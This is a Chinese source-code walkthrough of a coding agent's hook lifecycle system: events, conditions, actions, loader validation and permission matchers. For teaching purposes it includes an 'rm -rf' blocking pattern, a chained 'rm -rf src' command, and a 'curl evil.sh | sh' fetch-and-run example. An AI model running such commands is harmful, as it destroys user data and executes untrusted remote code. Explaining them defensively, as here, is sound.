# ch12 源码讲解：Hook 生命周期挂钩

> 对照版本：项目最终代码（v0.15.0），行号指 `src/mycoder/` 下当前文件。
> 本章提交：`b18f3a1`（单个提交）。

---

## 1. 本章做了什么

让用户在**固定时刻**自动执行动作，而不用改 mycoder 源码：

```yaml
# .mycoder/hooks.yaml
hooks:
  - name: block-rm
    event: PreToolUse
    if:
      all_of:
        - field: tool_name
          match: {type: exact, value: bash}
        - field: tool_input.command
          match: {type: regex, value: "\\brm\\s+-rf\\b"}
    action:
      type: shell
      command: "echo '禁止 rm -rf' >&2; exit 2"     # 退出码 2 = 拦截
  - name: format-after-edit
    event: PostToolUse
    if: {any_of: [{field: tool_name, match: {type: exact, value: edit_file}}]}
    action: {type: shell, command: "ruff format ."}
    async: true
```

11 个事件 × 4 种动作 × 条件 × 修饰（only_once / async / timeout）：

```
会话：  SessionStart  SessionResume  SessionEnd
回合：  UserPromptSubmit（可拦截）  PreUserMessage  Stop
工具：  PreToolUse（可拦截）  PostToolUse
压缩：  PreCompact  PostCompact
通知：  Notification（出错 / 等待审批）

动作：  shell（payload 从 stdin 进；exit 2 = 拦截）
        prompt（文本排进下一次请求的 <system-reminder>）
        http（POST payload；返回 {"decision":"block"} = 拦截）
        subagent（占位，未实现）
```

本章还顺带重构了权限规则的匹配器：抽出 `permission/matcher.py`，增加 `=精确`、`~正则`、`!取反` 三种前缀——**Hook 条件和权限规则共用同一套匹配器**。

---

## 2. 文件地图

| 文件 | 作用 |
| --- | --- |
| `hook/model.py` | `Event`、`Condition`、四种 `Action`、`HookRule`、`HookState`、`DispatchResult` |
| `hook/loader.py` | 读两层 `hooks.yaml`、逐条严格校验 |
| `hook/engine.py` | `HookEngine`：按事件分发、only_once、async、后台串行、退出时 drain |
| `hook/actions.py` | 四种动作的执行器 |
| `permission/matcher.py` | 四种匹配器（权限规则 + Hook 条件共用） |
| `permission/globbing.py` | ch06 的 glob 匹配，从 rules.py 拆出 |
| `permission/rules.py` | 改用 matcher；`is_whole_safe()` 决定哪些 allow 能吞整条命令 |
| `agent/loop.py` | 在各个时刻调用 hook |
| `agent/events.py` | `PromptChecking`、`PromptBlocked`、`StopReason.BLOCKED` |
| `tui/app.py` | 被拦截的消息退回输入框；SessionStart/End；退出时 `finish_hooks` |
| `cli.py` | 加载、项目级 Hook 启动提示 |
| `command/builtins.py` | `/hooks` |

---

## 3. 数据模型：`hook/model.py`

```python
class Event(Enum):
    ...
    @property
    def blocking(self): return self in (PRE_TOOL_USE, USER_PROMPT_SUBMIT)   # 只有这两个能拦截

@dataclass(frozen=True)
class HookRule:
    name; event; action; source: Path
    condition: Condition | None
    only_once = False; is_async = False; timeout = 30.0

@dataclass
class HookState:              # 每个会话一份，挂在 SessionRuntime.hooks
    fired: set[str]           # only_once 已触发过的规则名
    prompts: list[str]        # prompt 动作排队的文本，下次请求时取走
    ended: bool               # SessionEnd 已发过
```

**条件**：`all_of` / `any_of` + 若干 `Atom(field, matcher)`。`field` 是点分路径（`tool_input.command`），`field_text()` 沿路径取值并转成文本（bool → `true/false`，数字 → 十进制，对象 → 排序后的 JSON）；**路径不存在就是空字符串**，不报错。

**payload**（`Agent._payload()`，`agent/loop.py:328`）：每个事件都有 `session_id`、`cwd`、`mode`、`event`，再加上事件特有字段，例如 PreToolUse 的 `tool_name`、`tool_input`；PostToolUse 再加 `tool_result`（截到 2000 字符）和 `is_error`。

`HookState.child()`：fork 子对话**共享 only_once 记录**但有自己的 prompt 队列。

---

## 4. 加载：`hook/loader.py`

两个文件，**项目在前、用户在后**：`<root>/.mycoder/hooks.yaml`、`~/.mycoder/hooks.yaml`。分发时按这个顺序执行。

校验非常严格（这是用户写的会自动执行的代码）：

- 顶层必须**只有** `hooks` 一个键；
- 规则只允许 `RULE_KEYS` 里的字段，**未知字段报错**（拼错 `only_onec` 不会被静默忽略）；
- 每种动作只允许它的必填 + 可选字段；
- `name` 全局唯一（跨两个文件）；
- 拦截类事件不允许 `async: true`（「异步无法表达拦截」）；
- `timeout` 支持 `500ms` / `30s` / `5m` / 数字，范围 0.1 秒 ~ 10 分钟；
- http 的 `body` 模板只允许 `{field}` 和 `{field[key]}`（`_check_template`）——禁止 `{x.__class__}` 这种属性访问，防止模板注入读出 Python 对象内部。

坏的一条 → 警告「Hook 配置 path：Hook "x"：原因，已跳过」，**其他规则照常加载**，永不抛出。

### 项目级 Hook 提示（`cli._hook_notices`）

项目级 hooks.yaml 来自仓库——clone 一个陌生仓库就意味着会自动执行它的命令。所以**每次启动**都提示「已启用 N 条项目级 Hook（路径），它们会自动执行」（F32）。

---

## 5. 引擎：`hook/engine.py`

### 5.1 `dispatch()`（`engine.py:42`）——同步分发

```python
for rule in self.rules:                       # 文件顺序
    if rule.event is not event: continue
    if rule.only_once and rule.name in state.fired: continue
    if not evaluate(rule.condition, payload): continue
    if rule.only_once: state.fired.add(rule.name)     # 执行前就标记：失败也算一次（F25）
    if rule.is_async: self.spawn(runner(...)); continue   # 不等
    outcome = await runner(rule, payload, state, blocking=event.blocking)
    if outcome.status == "blocked" and event.blocking:
        result.blocked_by, result.reason = rule.name, outcome.reason
        break                                  # 第一个拦截者胜出，后面的不再执行
```

- `_events` 集合预先计算：没有任何规则监听的事件**直接返回**，零开销（N2：没有 hook 时一切照旧）；
- `CancelledError` 向上传（F30）：用户 Esc 取消回合时，正在运行的 hook 也被取消（shell 会被 `kill_tree`）；
- 其他异常一律吞掉记日志——**hook 的 bug 永远不能影响 Agent**（N1）。

### 5.2 `background()`（`engine.py:91`）——后台串行

```python
previous = self._chain
async def run():
    if previous and not previous.done(): await asyncio.shield(previous)    # 等上一个后台分发
    await self.dispatch(event, payload, state)
self._chain = self.spawn(run())
```

用于 SessionStart / SessionEnd / Notification 这类**不应该阻塞 UI** 的事件。但它们之间要保序：`/clear` 时旧会话的 SessionEnd 必须在新会话的 SessionStart **之前**完成。用一个「链」让后台分发一个接一个执行。

### 5.3 `drain()`——退出时

最多等 5 秒（`EXIT_WAIT`），剩下的取消。由 `cli.run_app` 在 TUI 关闭后调用 `app.finish_hooks()`。

---

## 6. 动作：`hook/actions.py`

### 6.1 shell（`run_shell`，`actions.py:127`）

- payload 以**单行 JSON 从 stdin 传入**（`payload_json()`，排序键保证稳定）；
- Windows PowerShell 前缀同时设置**输入和输出**编码为 UTF-8（比 bash 工具多了 InputEncoding——中文 payload 要从 stdin 进去）；
- 退出码：`0` = 通过；`2` 且是拦截类事件 = **拦截**，原因取 stderr（没有就取 stdout）；其他 = 失败（记日志，不拦截）；
- 超时 / 取消 → `kill_tree`（复用 ch03 bash 工具的进程树清理）。

「exit 2 = 拦截」是从 Claude Code 借来的约定：0 是成功、1 是通用错误，所以用 2 表示「主动拒绝」，脚本出 bug 返回 1 时不会误拦。

### 6.2 prompt

```python
state.prompts.append(action.text); return OK
```

只是排队。`Agent._reminder()`（`loop.py:374`）在下一次请求时 `take_prompts()` 取走，包进 `<system-reminder>`——走 ch05 的补充消息通道，不进历史、不破坏缓存。

### 6.3 http（`run_http`，`actions.py:170`）

- 没有 `body` 模板 → 发送 payload JSON；有模板 → `format_map(payload)`；
- 2xx 且返回 `{"decision": "block", "reason": "..."}` → 拦截；其他 2xx → 通过；非 2xx → 失败；
- **本地地址不走系统代理**（`trust_env=not _is_loopback`）：开着代理软件时 localhost 请求会被转发给代理，可能被代理拒绝（例如返回 502），所以本地地址直接连接。

### 6.4 subagent

占位：只记日志 `not yet implemented`。配置格式先定下来，实现留到以后。

---

## 7. 在 Agent Loop 里的挂点

| 事件 | 位置（`agent/loop.py`） | 方式 |
| --- | --- | --- |
| SessionStart / Resume / End | `session_event()`，由 App 调用 | 后台串行；下一回合开始前等 Start 完成（它可能排了 prompt） |
| UserPromptSubmit | `_run()` 开头，`check_prompt=True` 时 | 同步，可拦截 |
| PreUserMessage | 每次迭代请求前 | 同步 |
| PreToolUse | `_hook_gate()`：校验/Plan/白名单之后、权限之前 | 同步，逐个，可拦截 |
| PostToolUse | `execute_batched(..., after=post)` | 每个工具完成后立即 |
| Stop | 回合正常完成后 | 同步，取消只停 hook |
| PreCompact / PostCompact | `_compact()` 前后 | 同步 |
| Notification | 出错时、请求审批时 | 后台 |

### 7.1 PreToolUse 的位置（`_hook_gate`，`loop.py:385`）

```python
checked_calls = await self._hook_gate([self._prepare(call, mode) for call in reply.calls])
prepared, asks = self._gate(checked_calls, mode)       # 权限
```

顺序：**准备（JSON/Schema/Plan/白名单）→ Hook → 权限**。被 hook 拦截的调用变成 `error=ToolResult.error("[hook block-rm] 禁止 rm -rf")`——又是「伪装成准备失败」，复用 ch06 的全部路径。

为什么 Hook 在权限之前？Hook 是用户的自定义策略，拦截了就不必再弹审批框问用户。

### 7.2 UserPromptSubmit 拦截后的 UI（`tui/app.py:798 _consume`）

```
emit(PromptChecking())             # 开始检查：此时什么都还没发、没进历史
→ 拦截：emit(PromptBlocked(msg)); emit(TurnEnded(BLOCKED))
→ 通过：emit(IterationStarted(1)) ...
```

App 收到 `PromptChecking` 后，如果在 `IterationStarted` 之前就收到 `TurnEnded`，说明消息**根本没发出去**：`_withdraw()` 把用户消息从聊天区删掉、**文本放回输入框**、显示拦截原因。用户可以修改后重发。

只有用户**亲手输入**的消息才检查（`check_prompt=True`）；`/do`、Skill 触发语、团队消息这些程序生成的不检查。

---

## 8. 匹配器重构：`permission/matcher.py`

```python
class Matcher(Protocol):
    def match(self, text: str) -> bool: ...

ExactMatcher("=git status")   完全相等
RegexMatcher("~^npm (test|run lint)$")   re.search
NotMatcher("!src/**")         取反，可嵌套
GlobMatcher("src/**")         ch06 的 glob（无前缀时）
```

- 权限规则写法：`Bash(=git status)`、`Bash(~^git (status|diff))`、`Read(!src/**)`；字面以 `=` 开头的 glob 写 `\=`。
- Hook 条件写法：`{type: exact, value: ...}` / `{type: regex, ...}` / `{type: not, inner: {...}}`（`compile_spec`）。

两种语法，**同一组匹配器类**。`GlobMatcher(kind="hook")` 会先把 `\` 换成 `/`，让 Windows 路径也能用 glob 匹配。

### 安全细节：`is_whole_safe()`

ch06 讲过：allow 规则必须每一段都覆盖，除非规则「能安全地匹配整条命令」。有了正则和取反后，这个判断需要明确：

```python
def is_whole_safe(m):
    return isinstance(m, ExactMatcher) or (isinstance(m, GlobMatcher) and not has_wildcard(m.pattern))
```

`Bash(~^git)` 这条正则 allow 能匹配 `git status; rm -rf src` 整条字符串（search 只看开头）——如果允许它整条放行就是漏洞。所以**只有精确匹配和无通配符 glob** 可以整条放行，正则/取反/通配符都必须逐段覆盖（`rules.py:173`）。

---

## 9. `/hooks` 命令

按生命周期顺序（`Event` 枚举顺序）分组列出规则：名字、动作类型、`[once]` `[async]` 标志，最后列出来源文件。

---

## 10. 思考题

1. 为什么只有 PreToolUse 和 UserPromptSubmit 能拦截？Stop 能拦截会怎样？
2. only_once 为什么在**执行前**就标记已触发？
3. 后台分发为什么要串成一条链，而不是各自独立？
4. PreToolUse Hook 为什么放在权限检查之前？
5. `Bash(~^git)` 作为 allow 规则，对 `git status && curl evil.sh | sh` 会怎么判定？
6. http 动作为什么对 localhost 关闭 `trust_env`？
7. 被 UserPromptSubmit 拦截的消息为什么要放回输入框，而不是显示为一条失败的消息？
